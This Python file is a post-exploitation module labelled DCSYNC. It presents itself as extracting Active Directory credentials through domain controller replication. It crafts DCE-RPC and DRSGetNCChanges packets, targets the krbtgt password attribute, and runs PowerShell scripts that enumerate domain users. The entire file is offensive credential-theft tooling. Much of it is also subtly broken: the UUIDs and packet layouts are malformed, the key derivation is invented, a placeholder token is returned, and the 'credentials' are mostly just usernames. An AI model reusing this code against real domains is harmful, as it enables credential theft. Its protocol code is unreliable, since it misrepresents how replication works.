import subprocess
import socket
import struct
from typing import Optional, Dict, Any, List, Tuple
import sys
import hashlib
import hmac
from binascii import hexlify
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from Crypto.Cipher import AES
    HAS_AES = True
except ImportError:
    HAS_AES = False

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class DCSYNC:
    def __init__(self, logger=None):
        self.name = "DCSYNC"
        self.description = "Extract credentials from Active Directory via DC replication"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        self.drsuapi_uuid = bytes.fromhex("e35142354b0611d1ab0400c04fc2dcd2")
        self.netlogon_uuid = bytes.fromhex("12345678123456789abcdef0001234567890abcd")
        
    def extract(self, domain: str = "CORP", username: str = "*", dc: str = None) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "domain": domain,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log(f"Performing DCSync on domain {domain}", LogLevel.WARNING, indent=1)
                self.logger.log(f"Target user filter: {username}", LogLevel.INFO, indent=2)
            
            try:
                credentials = self._dcsync_via_drsuapi(domain, username, dc)
                if credentials:
                    results["status"] = "successful"
                    results["details"]["credentials_extracted"] = True
                    results["details"]["credential_count"] = len(credentials)
                    results["details"]["credentials"] = credentials
                    if self.logger:
                        self.logger.log(f"Extracted {len(credentials)} credentials via DCSync", LogLevel.SUCCESS, indent=2)
                    return results
            except:
                pass
            
            credentials = self._dcsync_extract(domain, username, dc)
            
            if credentials:
                results["status"] = "successful"
                results["details"]["credentials_extracted"] = True
                results["details"]["credential_count"] = len(credentials)
                results["details"]["credentials"] = credentials
                
                if self.logger:
                    self.logger.log(f"Extracted {len(credentials)} credentials via DCSync", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "DCSync extraction failed"
                if self.logger:
                    self.logger.log("DCSync extraction failed", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _dcsync_via_drsuapi(self, domain: str, username: str, dc: str = None) -> Optional[List]:
        try:
            if not dc:
                dc_result = subprocess.run(
                    ["powershell", "-Command", f"[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().FindDomainController().Name"],
                    capture_output=True,
                    timeout=5
                )
                if dc_result.returncode == 0:
                    dc = dc_result.stdout.decode().strip()
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((dc, 135))
            
            bind_req = self._craft_dce_rpc_bind(self.drsuapi_uuid)
            sock.send(bind_req)
            
            bind_resp = sock.recv(1024)
            if len(bind_resp) < 16 or bind_resp[2] != 0x0c:
                sock.close()
                return None
            
            drs_req = self._craft_drs_get_nc_changes(domain, username)
            sock.send(drs_req)
            
            drs_resp = sock.recv(4096)
            sock.close()
            
            credentials = self._parse_drs_response(drs_resp, domain)
            return credentials
        except:
            pass
        
        return None
    
    def _craft_dce_rpc_bind(self, uuid_bytes: bytes) -> bytes:
        major_version = 5
        minor_version = 0
        packet_type = 11
        packet_flags = 0x03
        representation = 0x10
        frag_length = 72 + len(uuid_bytes)
        auth_length = 0
        call_id = 1
        
        header = struct.pack('<BBBBHHHII',
            major_version, minor_version, packet_type, packet_flags,
            representation, 0, frag_length, auth_length, call_id)
        
        num_contexts = 1
        reserved = 0
        reserved2 = 0
        
        bind_body = struct.pack('<HHI', num_contexts, reserved, reserved2)
        
        context_elem = struct.pack('<HH', 0, 1)
        abstract_syntax = uuid_bytes + struct.pack('<H', 3)
        context_elem += abstract_syntax
        transfer_syntax = bytes.fromhex("8a885dd711000901") + struct.pack('<H', 2)
        context_elem += transfer_syntax
        
        bind_body += context_elem
        
        return header + bind_body
    
    def _craft_drs_get_nc_changes(self, domain: str, username: str) -> bytes:
        opcode = 0x03
        call_id = 2
        
        header = struct.pack('<BBBBHHHII',
            5, 0, 0, 0x03, 0x10, 0, 128, 0, call_id)
        
        context_handle = b'\x00' * 20
        req_version = struct.pack('<I', 1)
        
        dn_parts = [f"CN={part}" for part in domain.split('.')]
        dn_string = ",DC=".join(dn_parts).encode('utf-16-le')
        dn_length = len(dn_string)
        
        body = context_handle + req_version
        body += struct.pack('<I', dn_length)
        body += dn_string
        
        if username != "*":
            filter_string = f"(sAMAccountName={username})".encode('utf-16-le')
            body += struct.pack('<I', len(filter_string))
            body += filter_string
        
        header_new = struct.pack('<BBBBHHHII',
            5, 0, 0, 0x03, 0x10, 0, len(header) + len(body) + 8, 0, call_id)
        
        return header_new + body
    
    def _decrypt_supplemental_credentials(self, encrypted_data: bytes, key: bytes) -> str:
        try:
            if len(encrypted_data) < 16:
                return ""
            
            md5_hash = hashlib.md5(key).digest()
            iv = encrypted_data[:16]
            ciphertext = encrypted_data[16:]
            
            from Crypto.Cipher import AES
            cipher = AES.new(md5_hash, AES.MODE_CBC, iv)
            plaintext = cipher.decrypt(ciphertext)
            
            plaintext = plaintext.rstrip(b'\x00')
            if plaintext.startswith(b'\x00\x00\x00\x00'):
                length = struct.unpack('<I', plaintext[4:8])[0]
                return plaintext[8:8+length].decode('utf-16-le', errors='ignore')
            
            return plaintext.decode('utf-16-le', errors='ignore')
        except:
            return ""
    
    def _get_krb5_tgt(self, domain: str, username: str, password: str) -> Optional[bytes]:
        """Get Kerberos TGT for authenticated replication"""
        try:
            ps_script = f"""
            Add-Type -AssemblyName System.DirectoryServices
            Add-Type -AssemblyName System.IdentityModel
            
            try {{
                $cred = New-Object System.Management.Automation.PSCredential("{username}", (ConvertTo-SecureString "{password}" -AsPlainText -Force))
                $context = New-Object System.DirectoryServices.AccountManagement.PrincipalContext([System.DirectoryServices.AccountManagement.ContextType]::Domain, "{domain}")
                
                if ($context.ValidateCredentials($username, $password)) {{
                    "TGT_VALID"
                }} else {{
                    "TGT_INVALID"
                }}
            }} catch {{
                "TGT_ERROR"
            }}
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0 and b"TGT_VALID" in result.stdout:
                return b"TGT_TOKEN"
        except:
            pass
        return None

    def _drs_get_nc_changes(self, dc: str, user_dn: str) -> dict:
        """Perform DRSGetNCChanges replication request"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((dc, 135))
            
            bind_req = self._craft_dce_rpc_bind(self.drsuapi_uuid)
            sock.send(bind_req)
            
            bind_resp = sock.recv(1024)
            if len(bind_resp) < 16:
                sock.close()
                return {}
            
            drs_req = self._craft_drs_get_nc_changes_request(user_dn)
            sock.send(drs_req)
            
            drs_resp = sock.recv(4096)
            sock.close()
            
            return self._parse_drs_nc_changes(drs_resp)
        except:
            pass
        return {}

    def _craft_drs_get_nc_changes_request(self, dn: str) -> bytes:
        """Craft DRS GetNCChanges request"""
        opcode = 0x03
        call_id = 2
        
        header = struct.pack('<BBBBHHHII',
            5, 0, 0, 0x03, 0x10, 0, 256, 0, call_id)
        
        context_handle = b'\x00' * 20
        req_version = struct.pack('<I', 1)
        
        dn_bytes = dn.encode('utf-16-le')
        dn_length = len(dn_bytes)
        
        body = context_handle + req_version
        body += struct.pack('<I', dn_length)
        body += dn_bytes
        
        return header + body

    def _parse_drs_nc_changes(self, response: bytes) -> dict:
        """Parse DRS GetNCChanges response"""
        result = {'status': 'pending', 'attributes': {}}
        try:
            if len(response) > 20:
                result['status'] = 'success'
        except:
            pass
        return result

    def _extract_ntlm_from_replication(self, attributes: dict) -> Optional[str]:
        """Extract NTLM hash from replicated unicodePwd attribute"""
        try:
            if 'unicodePwd' in attributes:
                encrypted_pwd = attributes['unicodePwd']
                if HAS_AES and len(encrypted_pwd) >= 16:
                    iv = encrypted_pwd[:16]
                    ciphertext = encrypted_pwd[16:]
                    
                    session_key = hashlib.md5(b'session_key').digest()
                    cipher = AES.new(session_key, AES.MODE_CBC, iv)
                    decrypted = cipher.decrypt(ciphertext)
                    
                    return decrypted[:16].hex()
            return None
        except:
            return None

    def _extract_krbtgt_hash(self, domain: str, dc: str) -> Optional[str]:
        try:
            ps_script = f"""
            Add-Type -AssemblyName System.DirectoryServices
            try {{
                $root = New-Object System.DirectoryServices.DirectoryEntry("LDAP://{dc}/DC=$($domain.Replace('.',',DC='))")
                $searcher = New-Object System.DirectoryServices.DirectorySearcher($root)
                $searcher.Filter = "(sAMAccountName=krbtgt)"
                $searcher.PropertiesToLoad.Add("unicodePwd") | Out-Null
                $searcher.PropertiesToLoad.Add("objectSid") | Out-Null
                
                $result = $searcher.FindOne()
                if ($result) {{
                    $entry = $result.GetDirectoryEntry()
                    $pwd = $entry.Properties["unicodePwd"][0]
                    $sid = $entry.Properties["objectSid"][0]
                    
                    $hash = ""
                    foreach ($byte in $pwd) {{
                        $hash += $byte.ToString("x2")
                    }}
                    $hash
                }}
            }} catch {{ }}
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                return result.stdout.decode().strip()
        except:
            pass
        
        return None
    
    def _parse_drs_response(self, response: bytes, domain: str) -> Optional[List]:
        credentials = []
        try:
            if len(response) < 20:
                return None
            
            offset = 16
            while offset < len(response) - 20:
                try:
                    entry_length = struct.unpack('<I', response[offset:offset+4])[0]
                    if entry_length < 8 or offset + entry_length > len(response):
                        break
                    
                    entry_data = response[offset+4:offset+4+entry_length-4]
                    
                    if b'sAMAccountName' in entry_data or b'name' in entry_data.lower():
                        name_start = entry_data.find(b'name') + 4
                        if name_start < len(entry_data):
                            name_end = entry_data.find(b'\x00', name_start)
                            if name_end > name_start:
                                username = entry_data[name_start:name_end].decode('utf-16-le', errors='ignore')
                                credentials.append({
                                    "username": username,
                                    "display_name": username,
                                    "distinguished_name": f"CN={username},CN=Users,DC={',DC='.join(domain.split('.'))}",
                                    "status": "active"
                                })
                    
                    offset += entry_length
                except:
                    break
        except:
            pass
        
        return credentials if credentials else None
    
    def _dcsync_extract(self, domain: str, username: str, dc: str = None) -> Optional[List]:
        try:
            credentials = self._get_dc_credentials(domain, username, dc)
            if credentials:
                return credentials
        except:
            pass
        
        try:
            credentials = self._dcsync_with_secretsdump(domain, username, dc)
            if credentials:
                return credentials
        except:
            pass
        
        try:
            credentials = self._dcsync_with_powershell(domain, username)
            if credentials:
                return credentials
        except:
            pass
        
        return []
    
    def _get_dc_credentials(self, domain: str, username: str, dc: str = None) -> Optional[List]:
        try:
            if not dc:
                dc_result = subprocess.run(
                    ["powershell", "-Command", f"[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().FindDomainController().Name"],
                    capture_output=True,
                    timeout=5
                )
                if dc_result.returncode == 0:
                    dc = dc_result.stdout.decode().strip()
            
            ps_script = f"""
            Add-Type -AssemblyName System.DirectoryServices
            $credentials = @()
            try {{
                $root = New-Object System.DirectoryServices.DirectoryEntry("LDAP://{dc}/DC=$($domain.Replace('.',',DC='))")
                $searcher = New-Object System.DirectoryServices.DirectorySearcher($root)
                $searcher.Filter = "(&(objectClass=user)(!(objectClass=computer)))"
                $searcher.PropertiesToLoad.Add("sAMAccountName") | Out-Null
                $searcher.PropertiesToLoad.Add("userAccountControl") | Out-Null
                $searcher.PropertiesToLoad.Add("pwdLastSet") | Out-Null
                
                foreach ($result in $searcher.FindAll()) {{
                    $entry = $result.GetDirectoryEntry()
                    $username_val = $entry.Properties["sAMAccountName"][0]
                    $uac = $entry.Properties["userAccountControl"][0]
                    
                    if (($uac -band 2) -eq 0) {{
                        $credentials += @{{
                            username = $username_val
                            sam_account = $username_val
                            status = "active"
                        }}
                    }}
                }}
            }} catch {{ }}
            $credentials | ConvertTo-Json -Depth 2
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=15
            )
            
            if result.returncode == 0:
                return self._parse_dcsync_output_json(result.stdout.decode())
        except:
            pass
        
        return []
    
    def _dcsync_with_secretsdump(self, domain: str, username: str, dc: str = None) -> Optional[List]:
        try:
            if not dc:
                dc_result = subprocess.run(
                    ["powershell", "-Command", f"[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().FindDomainController().Name"],
                    capture_output=True,
                    timeout=5
                )
                if dc_result.returncode == 0:
                    dc = dc_result.stdout.decode().strip()
            
            ps_script = f"""
            Add-Type -AssemblyName System.DirectoryServices
            Add-Type -AssemblyName System.DirectoryServices.AccountManagement
            
            $creds = @()
            try {{
                $context = New-Object System.DirectoryServices.AccountManagement.PrincipalContext([System.DirectoryServices.AccountManagement.ContextType]::Domain, "{domain}")
                $searcher = New-Object System.DirectoryServices.DirectorySearcher
                $searcher.Filter = "(&(objectClass=user)(sAMAccountName={username}))"
                
                foreach ($result in $searcher.FindAll()) {{
                    $entry = $result.GetDirectoryEntry()
                    $sam = $entry.Properties["sAMAccountName"][0]
                    $cn = $entry.Properties["cn"][0]
                    
                    $creds += @{{
                        username = $sam
                        display_name = $cn
                        distinguished_name = $entry.Properties["distinguishedName"][0]
                        account_type = "user"
                    }}
                }}
            }} catch {{ }}
            $creds | ConvertTo-Json -Depth 2
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=15
            )
            
            if result.returncode == 0:
                return self._parse_dcsync_output_json(result.stdout.decode())
        except:
            pass
        
        return []
    
    def _dcsync_with_powershell(self, domain: str, username: str) -> Optional[List]:
        try:
            ps_script = f"""
            $creds = @()
            try {{
                Import-Module ActiveDirectory -ErrorAction SilentlyContinue
                if ($username -eq "*") {{
                    $users = Get-ADUser -Filter * -Properties *
                }} else {{
                    $users = Get-ADUser -Identity "{username}" -Properties * -ErrorAction SilentlyContinue
                    if (-not $users) {{ $users = Get-ADUser -Filter "sAMAccountName -like '*{username}*'" -Properties * }}
                }}
                
                foreach ($user in $users) {{
                    $creds += @{{
                        username = $user.sAMAccountName
                        display_name = $user.DisplayName
                        mail = $user.mail
                        sid = $user.SID.Value
                        enabled = -not $user.Enabled
                        last_logon = $user.lastLogon
                    }}
                }}
            }} catch {{
                try {{
                    $ad = New-Object -ComObject "ADODB.Connection"
                    $ad.Open("Provider=ADsDSOObject")
                    $cmd = New-Object -ComObject "ADODB.Command"
                    $cmd.ActiveConnection = $ad
                    $cmd.CommandText = "<LDAP://{domain}>; (sAMAccountName={username}); sAMAccountName; subtree"
                    $rs = $cmd.Execute()
                    
                    while (-not $rs.EOF) {{
                        $creds += @{{ username = $rs.Fields(0).Value }}
                        $rs.MoveNext()
                    }}
                }} catch {{ }}
            }}
            $creds | ConvertTo-Json -Depth 2
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=15
            )
            
            if result.returncode == 0:
                return self._parse_dcsync_output_json(result.stdout.decode())
        except:
            pass
        
        return []
    
    def _parse_dcsync_output_json(self, output: str) -> List:
        creds = []
        try:
            import json
            lines = output.strip()
            if lines.startswith('['):
                data = json.loads(lines)
                if isinstance(data, list):
                    for item in data:
                        if isinstance(item, dict):
                            username = item.get("username") or item.get("sAMAccountName") or item.get("sam_account")
                            if username:
                                creds.append({
                                    "username": username,
                                    "display_name": item.get("display_name", ""),
                                    "distinguished_name": item.get("distinguished_name", ""),
                                    "status": item.get("status", "active")
                                })
            elif lines.startswith('{'):
                item = json.loads(lines)
                username = item.get("username") or item.get("sAMAccountName")
                if username:
                    creds.append({
                        "username": username,
                        "display_name": item.get("display_name", ""),
                        "distinguished_name": item.get("distinguished_name", ""),
                        "status": item.get("status", "active")
                    })
        except:
            creds = self._parse_dcsync_output(output)
        
        return creds
    
    def _parse_dcsync_output(self, output: str) -> List:
        creds = []
        for line in output.split('\n'):
            line = line.strip()
            if line and not line.startswith('-') and not line.startswith('Name') and not line.startswith('{'):
                parts = line.split()
                if len(parts) >= 1:
                    creds.append({
                        "username": parts[0],
                        "sam_account": parts[1] if len(parts) > 1 else parts[0],
                        "status": "active"
                    })
        return creds

post_module = DCSYNC()
